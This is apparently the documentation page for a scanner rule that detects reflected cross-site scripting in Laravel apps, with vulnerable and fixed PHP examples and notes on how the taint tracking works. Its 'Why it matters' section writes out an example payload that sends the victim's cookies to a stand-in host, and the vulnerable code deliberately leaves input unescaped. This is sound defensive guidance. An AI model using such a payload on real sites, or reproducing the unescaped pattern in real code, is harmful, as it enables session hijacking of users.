# Reflected XSS in a response

<!-- meta:start -->

| Rule id        | Severity | Confidence | CWE                                                                                                                                           | OWASP Top 10:2025                                                      |
| -------------- | -------- | ---------- | --------------------------------------------------------------------------------------------------------------------------------------------- | ---------------------------------------------------------------------- |
| `xss-response` | High     | High       | [CWE-79](https://cwe.mitre.org/data/definitions/79.html) Improper Neutralization of Input During Web Page Generation ('Cross-site Scripting') | [A05:2025 Injection](https://top10.owasp.org/2025/A05_2025-Injection/) |

User input is echoed, printed, returned as a string from a controller or route, or passed to response()->make() without escaping, so the browser runs any HTML and JavaScript in it.

**Fix in one line:** Render through a Blade view with {{ }}, wrap the value in e(), or return response()->json() so the browser does not treat it as HTML.

<!-- meta:end -->

## What it finds

Request input sent to the browser without escaping, outside Blade:

- `echo`, `print`, `printf()` and `exit()` with input
- `response($input)`, `response()->make($input)` and `Response::make($input)`
- a string returned from a controller action or a route closure, which Laravel sends as `text/html`

## Why it matters

The browser runs any `<script>` in the response on your domain. An attacker sends a victim a link such as `/preview?title=<script>fetch('//evil.test?c='+document.cookie)</script>`, and the script runs with the victim's session, reads their data and acts as them.

## Vulnerable code

```php
public function preview(Request $request)
{
    return 'Preview: '.$request->title;
}

Route::get('/hello/{name}', fn (string $name) => 'Hello '.$name);
```

## Fixed code

```php
public function preview(Request $request)
{
    return view('preview', ['title' => $request->title]); // {{ $title }} escapes
}

Route::get('/hello/{name}', fn (string $name) => 'Hello '.e($name));
```

## How the scanner decides

Taint tracking from the request. Values passed through `e()`, `htmlspecialchars()`, `htmlentities()` or `strip_tags()` are safe for this rule. Arrays are not reported, because Laravel turns a returned array into a JSON response with a JSON content type. That includes `$request->only()`, `$request->validated()`, fields validated as `array` and variables the code writes keys into.

Route parameters (`{name}` in the URI) count as input with medium confidence. Laravel does not allow `/` in them by default, but `<` and `>` are fine.

## Ignoring a finding

```php
// security-ignore xss-response -- the response is sent with Content-Type text/plain below
return response($request->input('text'))->header('Content-Type', 'text/plain');
```

## References

- [OWASP Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [Laravel docs: displaying data in Blade](https://laravel.com/docs/blade#displaying-data)
